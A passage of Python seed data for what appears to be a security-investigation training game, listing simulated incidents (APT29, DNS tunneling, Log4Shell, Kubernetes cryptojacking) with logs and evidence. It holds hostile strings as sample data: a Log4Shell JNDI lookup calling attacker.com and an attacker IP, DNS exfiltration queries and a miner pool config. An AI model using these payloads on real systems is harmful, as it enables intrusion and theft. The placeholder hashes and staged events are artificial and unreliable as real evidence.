            "decisions": make_generic_decisions("APT29 Cyber Espionage Campaign", "APT Attack", "api.github.com/gists/a89f..."),
            "logs": [
                {"log_type": "Sysmon", "timestamp": "2026-07-27 16:45:00", "event_id": "3", "level": "CRITICAL", "raw_message": "Network Connection Initiated: rundll32.exe -> api.github.com:443 (Payload inside Gist comments)", "is_ioc": True}
            ],
            "evidence": [
                {"name": "Kerberos TGT Ticket Dump", "artifact_type": "Memory Dump", "content": "Ticket Granting Ticket (TGT) | ServiceName: krbtgt/domain.com | Lifetime: 10 years (Golden Ticket indicator)", "hash_md5": "8f90a1b2c3d4e5f60718293a4b5c6d7e"}
            ]
        },
        {
            "title": "DNS Tunneling Covert Exfiltration",
            "category": "DNS Tunneling",
            "severity": "High",
            "description": "Malware exfiltrated credit card databases by encoding hex payload strings inside subdomains of an attacker-controlled DNS authority (`<hex_data>.c2server.net`).",
            "difficulty": "Advanced",
            "points_max": 700,
            "mitre_tactics": "Exfiltration, Command and Control",
            "mitre_techniques": "T1071.004 (DNS Traffic Exfiltration), T1132.001 (Standard Encoding)",
            "recommended_tools": "DNS Query Log Analyzer, Wireshark, Zeek/Bro",
            "decisions": make_generic_decisions("DNS Tunneling Exfiltration", "DNS Tunneling", "c2server.net"),
            "logs": [
                {"log_type": "Sysmon", "timestamp": "2026-07-27 17:15:33", "event_id": "22", "level": "CRITICAL", "raw_message": "DNS Query: 4d6963726f736f667443617264.c2server.net | QueryType: TXT", "is_ioc": True}
            ],
            "evidence": [
                {"name": "DNS Query Log Capture", "artifact_type": "PCAP", "content": "Query Count: 14,200 requests/min | Entropy: 4.85 (High) | Domain: c2server.net", "hash_md5": "90a1b2c3d4e5f60718293a4b5c6d7e8f"}
            ]
        },
        {
            "title": "Zero-Day Remote Code Execution (Log4Shell / CVE-2021-44228)",
            "category": "Zero Day Exploit",
            "severity": "Critical",
            "description": "Attacker submitted a malicious JNDI lookup string (`${jndi:ldap://attacker.com/a}`) in the HTTP User-Agent header, triggering remote class execution on an internal Java web app.",
            "difficulty": "Expert",
            "points_max": 700,
            "mitre_tactics": "Initial Access, Execution",
            "mitre_techniques": "T1190 (Exploit Public-Facing Application), T1059 (Command and Scripting Interpreter)",
            "recommended_tools": "WAF, Log4j Scanner, Wireshark, Java Thread Dumps",
            "decisions": make_generic_decisions("Log4Shell Zero-Day Exploitation", "Zero Day Exploit", "45.137.21.9"),
            "logs": [
                {"log_type": "Apache", "timestamp": "2026-07-27 18:00:10", "source_ip": "45.137.21.9", "event_id": "200", "level": "CRITICAL", "raw_message": "User-Agent: ${jndi:ldap://45.137.21.9:1389/Exploit}", "is_ioc": True}
            ],
            "evidence": [
                {"name": "Exploit Payload PCAP", "artifact_type": "PCAP", "content": "LDAP Connection established to 45.137.21.9:1389 -> Downloaded Exploit.class", "hash_md5": "01a2b3c4d5e6f708192a3b4c5d6e7f80"}
            ]
        },
        {
            "title": "Corporate Kubernetes Cluster Cryptojacking Botnet",
            "category": "Cryptojacking",
            "severity": "Medium",
            "description": "An exposed Kubernetes Dashboard without authentication allowed attackers to deploy XMRig Monero miner pod containers across all worker nodes, maxing out CPU utilization.",
            "difficulty": "Beginner",
            "points_max": 700,
            "mitre_tactics": "Resource Hijacking, Initial Access",
            "mitre_techniques": "T1496 (Resource Hijacking), T1190 (Exploit Public-Facing Application)",
            "recommended_tools": "Kubectl Audit Logs, Prometheus, Container Security Scanner",
            "decisions": make_generic_decisions("Kubernetes Cryptojacking Pod", "Cryptojacking", "pool.supportxmr.com"),
            "logs": [
                {"log_type": "Linux", "timestamp": "2026-07-27 19:30:00", "event_id": "KUBE_AUDIT", "level": "WARNING", "raw_message": "Pod Created: name=xmrig-miner-pod | image=bitnami/xmrig:latest | CPU Request=100%", "is_ioc": True}
            ],
            "evidence": [
                {"name": "XMRig Config JSON", "artifact_type": "Disk Image", "content": "\"pools\": [{\"url\": \"stratum+tcp://pool.supportxmr.com:3333\", \"user\": \"44AFFq5k...\"}]", "hash_md5": "1a2b3c4d5e6f708192a3b4c5d6e7f801"}
            ]
        }
    ]

if __name__ == '__main__':
    from app import create_app
    app = create_app()
    with app.app_context():
        db.create_all()
        seed_database()
